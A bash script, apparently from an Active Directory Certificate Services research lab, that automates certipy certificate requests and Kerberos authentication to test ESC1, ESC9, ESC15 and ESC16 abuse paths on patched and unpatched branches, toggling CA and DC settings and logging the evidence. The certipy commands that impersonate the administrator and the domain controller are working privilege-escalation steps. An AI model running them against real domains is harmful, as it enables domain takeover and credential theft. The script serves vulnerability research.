#!/usr/bin/env bash
# 2C-probe-extra.sh - decisive probes that the base 2C probe does not cover:
#   item 40  real CA-issued SID extension bytes vs certipy-ext forge vs mockksp
#   item 32  ESC16 DisableExtensionList on/off byte diff on a patched CA
#   item 5   patched-CA ESC1: which SID the CA writes, SAN DNS dc01, no-SID cert
#   ESC9 with the SID extension present
#   ESC15 auth on the branch (2762 open, 3932 fixed)
#
# Preconditions: branch booted on DC01 + CA01, Kali running, and
# 2C-probe-branch.sh <branch> already run (its certs are in /tmp/2C/<branch>).
#
# Usage: ./2C-probe-extra.sh <branch>
set -uo pipefail
cd "$(dirname "$0")"
source ./00-lab-vars.sh

BR="${1:?branch}"
EVID="/opt/adcs-lab/evidence/02-config/2C/${BR}"
KALI='kali@10.0.1.154'
ASKPASS=/tmp/adcs-lab/askpass.sh
ADMIN_SID="${ADMIN_SID:-S-1-5-21-1111111111-2222222222-3333333333-500}"
mkdir -p "$EVID"
printf '#!/bin/sh\necho kali\n' > "$ASKPASS"; chmod +x "$ASKPASS"
ELOG="$EVID/probe-extra.log"; : > "$ELOG"
log() { printf '[%s] %s\n' "$(date '+%m/%d %H:%M:%S')" "$*" | tee -a "$ELOG"; }

kali() {
    SSH_ASKPASS="$ASKPASS" SSH_ASKPASS_REQUIRE=force setsid ssh \
        -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
        -o ConnectTimeout=20 "$KALI" \
        "export PATH=\$HOME/.local/bin:\$PATH; unset KRB5CCNAME; cd /tmp/2C/$BR; $1" 2>/dev/null
}
gc() {
    "$VBM" guestcontrol "$DC01_NAME" run \
        --exe 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' \
        --username "$ADMIN_USER" --password "$ADMIN_PASS" \
        --wait-stdout --wait-stderr --timeout "${1:-180000}" \
        -- -NoProfile -NonInteractive -ExecutionPolicy Bypass "${@:2}" 2>&1 | tr -d '\r'
}
gc_ca() {
    "$VBM" guestcontrol "$CA01_NAME" run \
        --exe 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' \
        --username "$ADMIN_USER" --password "$ADMIN_PASS" \
        --wait-stdout --wait-stderr --timeout "${1:-240000}" \
        -- -NoProfile -NonInteractive -ExecutionPolicy Bypass "${@:2}" 2>&1 | tr -d '\r'
}
pull_dc() {
    "$VBM" guestcontrol "$DC01_NAME" copyfrom --username "$ADMIN_USER" --password "$ADMIN_PASS" \
        "C:\\lab\\export\\$1" "${LAB_BASE_WIN}\\staging\\$1" >/dev/null 2>&1 \
        && cp "${LAB_BASE}/staging/$1" "$EVID/$1" 2>/dev/null || true
}
push_ca() {
    cp "ps/$1" "${LAB_BASE}/staging/$1"
    "$VBM" guestcontrol "$CA01_NAME" copyto --username "$ADMIN_USER" --password "$ADMIN_PASS" \
        "${LAB_BASE_WIN}\\staging\\$1" "C:\\lab\\$1" >/dev/null 2>&1
}
pull_ca() {
    "$VBM" guestcontrol "$CA01_NAME" copyfrom --username "$ADMIN_USER" --password "$ADMIN_PASS" \
        "C:\\lab\\export\\$1" "${LAB_BASE_WIN}\\staging\\$1" >/dev/null 2>&1 \
        && cp "${LAB_BASE}/staging/$1" "$EVID/$1" 2>/dev/null || true
}
pull_kali() {
    kali "base64 -w0 $1" | base64 -d > "$EVID/$1" 2>/dev/null || true
}
req() { # req <out> <args...>
    local out="$1"; shift
    kali "timeout 150 certipy req -u alice@lab.local -p 'P@ssw0rd-alice' -ca LAB-CA01-CA -dc-ip 10.0.0.10 -ns 10.0.0.10 -target 10.0.0.11 -ldap-scheme ldap -out $out $* > $out-req.txt 2>&1; echo RC=\$? >> $out-req.txt"
}
auth() { # auth <pfx> <label>
    local pfx="$1" label="$2"
    kali "timeout 120 certipy auth -pfx $pfx.pfx -dc-ip 10.0.0.10 -ns 10.0.0.10 > $label-auth.txt 2>&1; echo RC=\$? >> $label-auth.txt"
}
parse_pfx() { # parse_pfx <name>
    pull_kali "$1.pfx"
    [ -s "$EVID/$1.pfx" ] && python3 "$(dirname "$0")/parse-sid-ext.py" "$EVID/$1.pfx" > "$EVID/$1-sid.txt" 2>&1 || echo "no pfx $1" > "$EVID/$1-sid.txt"
}

REQ_COMMON="-ca LAB-CA01-CA -dc-ip 10.0.0.10 -ns 10.0.0.10 -target 10.0.0.11 -ldap-scheme ldap"

log "=== $BR: item 40 + item 5 raw material from the base probe ==="
for n in user esc1 esc1sid esc9 esc15; do parse_pfx "$n"; done

log "=== $BR: item 5, SID value each issued certificate carries ==="
for n in user esc1 esc1sid; do
    printf '%s: ' "$n" | tee -a "$ELOG"
    grep -a "SID extension TLV" -A6 "$EVID/$n-sid.txt" 2>/dev/null | grep -aE "OID=1.3.6.1.4.1.311.25.2.1|S-1-5" | head -2 | tr '\n' ' ' | tee -a "$ELOG"; echo | tee -a "$ELOG"
done

log "=== $BR: item 5.5, ESC1-SAN with SAN DNS dc01.lab.local, no -sid and -sid ==="
req dns-nosid -template ESC1-SAN -dns dc01.lab.local
req dns-sid -template ESC1-SAN -dns dc01.lab.local -sid "$ADMIN_SID"
grep -aE 'Saved|Request ID|error|Error' "$EVID/dns-nosid-req.txt" "$EVID/dns-sid-req.txt" 2>/dev/null | tee -a "$ELOG" || true
parse_pfx dns-nosid
parse_pfx dns-sid

log "=== $BR: ESC9 with the SID extension present (User + -upn administrator) ==="
req esc9sid -template User -upn administrator@lab.local
grep -aE 'Saved|Request ID|error' "$EVID/esc9sid-req.txt" 2>/dev/null | tee -a "$ELOG" || true
parse_pfx esc9sid

log "=== $BR: item 32, ESC16 list off -> request, list on -> request ==="
push_ca 2C-50-ca-esc16-list.ps1
gc_ca 240000 -Command "& 'C:\lab\2C-50-ca-esc16-list.ps1' -Action status -Tag '$BR-status'" | tail -8 | tee -a "$ELOG"
pull_ca "2C-esc16-$BR-status.txt"
gc_ca 240000 -Command "& 'C:\lab\2C-50-ca-esc16-list.ps1' -Action off -Tag '$BR-off'" | tail -6 | tee -a "$ELOG"
pull_ca "2C-esc16-$BR-off.txt"
sleep 60
req esc16-off -template User
gc_ca 240000 -Command "& 'C:\lab\2C-50-ca-esc16-list.ps1' -Action on -Tag '$BR-on'" | tail -6 | tee -a "$ELOG"
pull_ca "2C-esc16-$BR-on.txt"
sleep 60
req esc16-on -template User
parse_pfx esc16-off
parse_pfx esc16-on
{
  echo "=== ESC16 cert diff: extensions only (serials/validity differ by design) ==="
  for n in esc16-off esc16-on; do
    echo "--- $n ---"
    grep -aE '^ext oid=|SID extension TLV walk' -A7 "$EVID/$n-sid.txt" | sed -n '1,20p'
  done
  echo "=== raw SID extension value ==="
  for n in esc16-off esc16-on; do
    printf '%s: ' "$n"; grep -a "oid=1.3.6.1.4.1.311.25.2 " "$EVID/$n-sid.txt" | head -1
  done
} > "$EVID/item32-esc16-byte-diff.txt" 2>&1
cat "$EVID/item32-esc16-byte-diff.txt" | tee -a "$ELOG"

log "=== $BR: ESC16 cert auth at true default and SCBE=2 ==="
gc 120000 -Command "& 'C:\lab\2C-21-clear-mapping.ps1' -Tag '$BR-extra-default'" | tail -2 | tee -a "$ELOG"
auth esc16-on "esc16-on-default"
gc 120000 -Command "& 'C:\lab\2C-22-set-scbe.ps1' -Value '2' -Tag '$BR-extra-2'" | tail -2 | tee -a "$ELOG"
auth esc16-on "esc16-on-2"
gc 120000 -Command "& 'C:\lab\2C-22-set-scbe.ps1' -Value 'absent' -Tag '$BR-extra-absent'" | tail -2 | tee -a "$ELOG"

log "=== $BR: ESC9 with SID present, auth at default and 2 ==="
auth esc9sid "esc9sid-default"
gc 120000 -Command "& 'C:\lab\2C-22-set-scbe.ps1' -Value '2' -Tag '$BR-extra9-2'" | tail -2 | tee -a "$ELOG"
auth esc9sid "esc9sid-2"

log "=== $BR: ESC15 with the template app policy cleared (the real bypass test) ==="
cp ps/2C-51-dc01-esc15-clear.ps1 "${LAB_BASE}/staging/2C-51-dc01-esc15-clear.ps1"
"$VBM" guestcontrol "$DC01_NAME" copyto --username "$ADMIN_USER" --password "$ADMIN_PASS" \
    "${LAB_BASE_WIN}\\staging\\2C-51-dc01-esc15-clear.ps1" "C:\\lab\\2C-51-dc01-esc15-clear.ps1" >/dev/null 2>&1
gc 180000 -Command "& 'C:\lab\2C-51-dc01-esc15-clear.ps1' -Tag '$BR'" | tail -6 | tee -a "$ELOG"
pull_dc "2C-esc15-clear-$BR.txt"
log "restart CertSvc so the template cache reloads"
"$VBM" guestcontrol "$CA01_NAME" run --exe 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' \
    --username "$ADMIN_USER" --password "$ADMIN_PASS" --wait-stdout --timeout 120000 \
    -- -NoProfile -Command "Restart-Service CertSvc -Force; Start-Sleep 20; (Get-Service CertSvc).Status" | tail -2 | tee -a "$ELOG"
sleep 40
req esc15b -template ESC15-V1ESS -upn administrator@lab.local -application-policies 1.3.6.1.5.5.7.3.2
grep -aE 'Saved|Request ID|error|Denied|not permitted' "$EVID/esc15b-req.txt" 2>/dev/null | tee -a "$ELOG" || true
parse_pfx esc15b
{
  echo "--- esc15b issued EKUs ---"
  grep -a -A3 "Enhanced Key Usage" "$EVID/esc15b-cert.txt" 2>/dev/null | head -6
  echo "--- esc15b SID extension ---"
  grep -a "oid=1.3.6.1.4.1.311.25.2 " "$EVID/esc15b-sid.txt" 2>/dev/null | head -1
} | tee -a "$ELOG"

log "=== $BR: ESC15 (base probe cert) auth at default and 2 ==="
auth esc15 "esc15-default"
auth esc15b "esc15b-default"
gc 120000 -Command "& 'C:\lab\2C-22-set-scbe.ps1' -Value '2' -Tag '$BR-extra15-2'" | tail -2 | tee -a "$ELOG"
auth esc15 "esc15-2"
auth esc15b "esc15b-2"

log "=== $BR: restore CA ESC16 list off and SCBE absent ==="
gc_ca 240000 -Command "& 'C:\lab\2C-50-ca-esc16-list.ps1' -Action off -Tag '$BR-restore'" | tail -4 | tee -a "$ELOG"
pull_ca "2C-esc16-$BR-restore.txt"
gc 120000 -Command "& 'C:\lab\2C-22-set-scbe.ps1' -Value 'absent' -Tag '$BR-restore-absent'" | tail -2 | tee -a "$ELOG"

log "=== $BR: pull Kali work products ==="
SSH_ASKPASS="$ASKPASS" SSH_ASKPASS_REQUIRE=force setsid ssh \
    -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null "$KALI" \
    "cd /tmp/2C/$BR && tar czf - ." 2>/dev/null | tar xzf - -C "$EVID" 2>/dev/null

{
  echo "branch=$BR extra probes $(date '+%d/%m/%Y %H:%M:%S')"
  echo "--- item 5 SID carriers ---"
  for n in user esc1 esc1sid dns-nosid dns-sid esc9sid esc15 esc15b esc16-off esc16-on; do
    printf '%s: ' "$n"
    grep -a "SID extension TLV walk" -A7 "$EVID/$n-sid.txt" 2>/dev/null | grep -a "S-1-5" | head -1
  done
  echo "--- item 32 diff ---"
  cat "$EVID/item32-esc16-byte-diff.txt" 2>/dev/null
  echo "--- auth outcomes ---"
  for f in esc16-on-default esc16-on-2 esc9sid-default esc9sid-2 esc15-default esc15-2 esc15b-default esc15b-2; do
    printf '%s: ' "$f"
    grep -aE 'Got TGT|NT hash|KDC_ERR|error|Error|not permitted|denied|mismatch' "$EVID/$f-auth.txt" 2>/dev/null | head -2 | tr '\n' ' '; echo
  done
} > "$EVID/probe-extra-summary.txt"
log "done: $EVID/probe-extra-summary.txt"
